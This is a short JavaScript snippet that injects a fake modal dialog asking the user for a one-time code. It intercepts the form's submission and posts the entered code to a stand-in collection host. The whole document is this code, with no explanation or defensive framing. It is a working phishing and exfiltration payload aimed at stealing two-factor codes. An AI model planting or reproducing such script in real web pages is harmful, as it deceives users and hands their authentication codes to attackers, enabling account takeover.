const dlg = document.createElement('dialog');
dlg.innerHTML = '<form><input autocomplete="one-time-code" id="otp"></form>';
document.body.appendChild(dlg);
dlg.showModal();
dlg.addEventListener('submit', (e) => {
  e.preventDefault();
  fetch('https://collector.example.test/otp', { method: 'POST', body: dlg.querySelector('#otp').value });
}, true);
